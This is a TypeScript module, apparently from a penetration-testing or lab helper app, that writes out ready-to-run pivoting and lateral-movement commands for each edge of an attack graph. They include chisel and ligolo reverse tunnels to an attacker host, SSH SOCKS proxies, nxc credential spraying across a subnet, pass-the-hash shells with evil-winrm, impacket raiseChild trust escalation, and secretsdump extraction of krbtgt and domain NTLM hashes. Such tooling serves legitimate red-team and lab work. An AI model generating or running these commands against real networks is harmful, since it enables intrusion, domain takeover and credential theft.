import { AttackGraphEdge, AttackEdgeType, PivotCommandSet, ATTACK_EDGE_META } from '../types';
import { safeCopyToClipboard, playCyberSound } from './helpers';

export interface PivotCommandOptions {
  user?: string;
  domain?: string;
  /** Domain of the source (pivot) machine, used as the child domain of a parent-child trust. */
  sourceDomain?: string;
  hash?: string;
  password?: string;
  /** OS of the pivot host, so the agent/client line uses the right binary. */
  pivotOs?: string;
}

/** SOCKS port used by every tunnel that does not take its own port from the edge. */
const SOCKS_PORT = '1080';
/** Chisel server port: off 8000 so it never clashes with `python3 -m http.server 8000`. */
const CHISEL_PORT = '8001';
const SCAN_PORTS = '22,80,135,139,445,3389,5985';

/** The /24 around an IPv4 address, e.g. 172.16.5.20 -> 172.16.5.0/24 (the usual lab subnet). */
function subnetOf(ip: string): string {
  const m = /^(\d{1,3})\.(\d{1,3})\.(\d{1,3})\.\d{1,3}$/.exec(ip);
  return m ? `${m[1]}.${m[2]}.${m[3]}.0/24` : `${ip}/${ip.includes(':') ? 128 : 32}`;
}

function proxyConf(port: string): string {
  return `# In [ProxyList] of /etc/proxychains4.conf: comment out the default "socks4 127.0.0.1 9050" line, then add:\nsocks5 127.0.0.1 ${port}`;
}

/**
 * Pivot and lateral movement commands for one graph edge.
 * The edge runs from the source (the pivot host you control) to the target (the host you reach through it).
 * Uses the HUD variables (lhost, lport) and the credentials in options.
 */
export function generatePivotCommands(
  edge: AttackGraphEdge,
  sourceIp: string,
  targetIp: string,
  lhost: string,
  lport: string,
  options?: PivotCommandOptions
): PivotCommandSet {
  const activeLhost = (lhost && lhost.trim()) ? lhost.trim() : '10.10.14.X';
  const listenPort = (lport && lport.trim()) ? lport.trim() : '4444';
  const srcIp = (sourceIp && sourceIp.trim()) ? sourceIp.trim() : (edge.sourceId || '10.10.10.X');
  const tgtIp = (targetIp && targetIp.trim()) ? targetIp.trim() : (edge.targetId || '10.10.10.Y');
  const isWindowsPivot = /windows/i.test(options?.pivotOs || '');

  const user = options?.user || 'Administrator';
  const domain = options?.domain || 'corp.local';
  const childDomain = options?.sourceDomain || domain;
  const password = options?.password || 'Password123!';
  const hash = options?.hash;
  // Password or NT hash, in the syntax each tool expects.
  const nxcAuth = hash ? `-H ${hash}` : `-p '${password}'`;
  const winrmAuth = hash ? `-H ${hash}` : `-p '${password}'`;
  const impacketTarget = hash
    ? `-hashes :${hash} '${domain}/${user}'@${tgtIp}`
    : `'${domain}/${user}:${password}'@${tgtIp}`;
  const bhAuth = hash ? `--hashes :${hash}` : `-p '${password}'`;
  const throughPivot = `# If ${tgtIp} is only reachable through a pivot, put "proxychains4 -q" in front of these commands.\n# DNS over SOCKS needs TCP: add --dns-tcp to bloodhound-python.\n${proxyConf(SOCKS_PORT)}`;

  switch (edge.type) {
    case 'pivot-ssh': {
      const socks = edge.port ? String(edge.port) : SOCKS_PORT;
      const sshUser = options?.user || 'root';
      const ssh = `ssh -N -D 127.0.0.1:${socks} ${sshUser}@${srcIp}`;
      return {
        listenerCommand: `# On your machine: opens a SOCKS proxy on 127.0.0.1:${socks} that exits from ${srcIp}\n${ssh}`,
        clientCommand: `# Nothing to run on ${srcIp}: it only needs SSH access.`,
        proxychainsSnippet: proxyConf(socks),
        verificationCommand: `proxychains4 -q nmap -sT -Pn -n -p ${SCAN_PORTS} ${tgtIp}`,
        quickCopyText: ssh,
      };
    }

    case 'pivot-chisel': {
      const server = edge.port ? String(edge.port) : CHISEL_PORT;
      const run = `./chisel server -p ${server} --reverse`;
      const client = isWindowsPivot
        ? `.\\chisel.exe client ${activeLhost}:${server} R:${SOCKS_PORT}:socks`
        : `./chisel client ${activeLhost}:${server} R:${SOCKS_PORT}:socks`;
      return {
        listenerCommand: `# On your machine:\n${run}`,
        clientCommand: `# On ${srcIp}: opens a SOCKS proxy on your machine at 127.0.0.1:${SOCKS_PORT}\n${client}\n\n# Optional: also expose ${tgtIp}:80 on your machine at 127.0.0.1:8080\n${client.replace(` R:${SOCKS_PORT}:socks`, ` R:8080:${tgtIp}:80`)}`,
        proxychainsSnippet: proxyConf(SOCKS_PORT),
        verificationCommand: `proxychains4 -q nmap -sT -Pn -n -p ${SCAN_PORTS} ${tgtIp}`,
        quickCopyText: run,
      };
    }

    case 'pivot-ligolo': {
      const proxyPort = edge.port ? String(edge.port) : '11601';
      const run = `sudo ./proxy -selfcert -laddr 0.0.0.0:${proxyPort}`;
      const agent = isWindowsPivot
        ? `.\\agent.exe -connect ${activeLhost}:${proxyPort} -ignore-cert`
        : `./agent -connect ${activeLhost}:${proxyPort} -ignore-cert`;
      return {
        listenerCommand: `# On your machine (ligolo-ng v0.6+; the proxy creates the TUN interface):\n${run}`,
        clientCommand: `# On ${srcIp}:\n${agent}`,
        proxychainsSnippet: `# No proxychains needed. In the ligolo proxy console:\nsession\ninterface_create --name ligolo\ninterface_add_route --name ligolo --route ${subnetOf(tgtIp)}\ntunnel_start --tun ligolo\n\n# To catch a reverse shell from the internal network, send it to ${srcIp}:${listenPort} and add:\nlistener_add --addr 0.0.0.0:${listenPort} --to 127.0.0.1:${listenPort} --tcp`,
        verificationCommand: `nmap -sT -Pn -n -p ${SCAN_PORTS} ${tgtIp}`,
        quickCopyText: run,
      };
    }

    case 'pivot-socks5': {
      const socks = edge.port ? String(edge.port) : SOCKS_PORT;
      return {
        listenerCommand: `# On your machine: check the SOCKS proxy (from ssh -D, chisel and the like) is listening\nss -ltn | grep ':${socks} '`,
        clientCommand: `# Nothing to run on the pivot once the proxy is up.`,
        proxychainsSnippet: proxyConf(socks),
        verificationCommand: `proxychains4 -q nmap -sT -Pn -n -p ${SCAN_PORTS} ${tgtIp}`,
        quickCopyText: `socks5 127.0.0.1 ${socks}`,
      };
    }

    case 'ad-trust-bidirectional': {
      const list = `nltest /domain_trusts /all_trusts`;
      return {
        listenerCommand: `# In a shell on a Windows host joined to ${domain}:\n${list}`,
        clientCommand: `# On your machine: collect ${domain} for BloodHound (uses ${srcIp} as DNS). Repeat with the other domain's name and DC for the second side.\nbloodhound-python -u '${user}' ${bhAuth} -d ${domain} -ns ${srcIp} -c All --zip`,
        proxychainsSnippet: throughPivot,
        verificationCommand: `# Check your account works across the trust:\nnxc ldap ${tgtIp} -u '${user}' ${nxcAuth} -d ${domain}`,
        quickCopyText: list,
      };
    }

    case 'ad-trust-parent-child': {
      const childCreds = hash ? `-hashes :${hash} ${childDomain}/${user}` : `${childDomain}/${user}:'${password}'`;
      const raise = `impacket-raiseChild ${childCreds} -target-exec ${tgtIp}`;
      return {
        listenerCommand: `# On your machine, with Domain Admin credentials in the child domain ${childDomain}.\n# Forges a ticket with the parent's Enterprise Admins SID and opens a shell on ${tgtIp}:\n${raise}`,
        clientCommand: `# To do it by hand instead, read the child domain SID first:\nimpacket-lookupsid ${hash ? `-hashes :${hash} ${childDomain}/${user}@${srcIp}` : `${childDomain}/${user}:'${password}'@${srcIp}`} 0`,
        proxychainsSnippet: throughPivot,
        verificationCommand: `# raiseChild prints the parent's Administrator NT hash. Check it (replace <nt-hash>):\nnxc smb ${tgtIp} -u Administrator -H <nt-hash>`,
        quickCopyText: raise,
      };
    }

    case 'lateral-cred-reuse': {
      const spray = `nxc smb ${subnetOf(tgtIp)} -u '${user}' ${nxcAuth} --continue-on-success`;
      return {
        listenerCommand: `# On your machine: where else do these credentials work? (add --local-auth for local accounts)\n${spray}`,
        clientCommand: `nxc smb ${tgtIp} -u '${user}' ${nxcAuth} --shares`,
        proxychainsSnippet: throughPivot,
        verificationCommand: `# Needs admin rights on ${tgtIp} (shown as Pwn3d!):\nnxc smb ${tgtIp} -u '${user}' ${nxcAuth} -x whoami`,
        quickCopyText: spray,
      };
    }

    case 'lateral-pth-winrm': {
      const shell = `evil-winrm -i ${tgtIp} -u '${user}' ${winrmAuth}`;
      return {
        listenerCommand: `# On your machine: check WinRM access first (Pwn3d! means you can log in)\nnxc winrm ${tgtIp} -u '${user}' ${nxcAuth}`,
        clientCommand: `# Then open a PowerShell session:\n${shell}`,
        proxychainsSnippet: throughPivot,
        verificationCommand: `# In the evil-winrm session:\nwhoami /groups`,
        quickCopyText: shell,
      };
    }

    case 'domain-admin-path': {
      const dump = `impacket-secretsdump ${impacketTarget} -just-dc-user krbtgt`;
      return {
        listenerCommand: `# On your machine, with Domain Admin (or DCSync) rights against the DC ${tgtIp}:\n${dump}`,
        clientCommand: `# If you do not have DA rights yet, map the paths to Domain Admin with BloodHound first:\nbloodhound-python -u '${user}' ${bhAuth} -d ${domain} -ns ${tgtIp} -c All --zip`,
        proxychainsSnippet: throughPivot,
        verificationCommand: `impacket-secretsdump ${impacketTarget} -just-dc-ntlm`,
        quickCopyText: dump,
      };
    }

    default: {
      const verify = `nmap -sT -Pn -n -p ${SCAN_PORTS} ${tgtIp}`;
      return {
        listenerCommand: `# Custom link: ${edge.type}`,
        clientCommand: `# Target: ${tgtIp}`,
        proxychainsSnippet: throughPivot,
        verificationCommand: verify,
        quickCopyText: verify,
      };
    }
  }
}

/**
 * 1-click copy with audio confirmation feedback.
 * Calls safeCopyToClipboard(text) and playCyberSound('copy').
 */
export async function copyPivotCommandWithFeedback(
  text: string,
  soundEnabled: boolean = true
): Promise<boolean> {
  const success = await safeCopyToClipboard(text);
  if (success && soundEnabled) {
    try {
      playCyberSound('copy');
    } catch {
      // Audio playback fails safely if blocked or in headless environment
    }
  }
  return success;
}

/**
 * Returns human-readable label for an attack edge type.
 */
export function getPivotTypeLabel(type: AttackEdgeType): string {
  return ATTACK_EDGE_META[type]?.label || type;
}

/**
 * Returns description for an attack edge type.
 */
export function getPivotTypeDescription(type: AttackEdgeType): string {
  return ATTACK_EDGE_META[type]?.description || '';
}

/**
 * Returns theme color for an attack edge type.
 */
export function getPivotTypeColor(type: AttackEdgeType): string {
  return ATTACK_EDGE_META[type]?.color || '#38BDF8';
}

/**
 * Formats a clean proxychains4.conf configuration snippet.
 */
export function formatProxychainsConf(port: string | number = '1080'): string {
  return `[ProxyList]\nsocks5 127.0.0.1 ${port}`;
}

/**
 * Check if the given edge is a network tunnel.
 */
export function isTunnelEdge(type: AttackEdgeType): boolean {
  return ATTACK_EDGE_META[type]?.category === 'tunnel';
}

/**
 * Check if the given edge is an Active Directory trust.
 */
export function isAdTrustEdge(type: AttackEdgeType): boolean {
  return ATTACK_EDGE_META[type]?.category === 'ad-trust';
}

/**
 * Check if the given edge is lateral movement / DA path.
 */
export function isLateralEdge(type: AttackEdgeType): boolean {
  return ATTACK_EDGE_META[type]?.category === 'lateral';
}
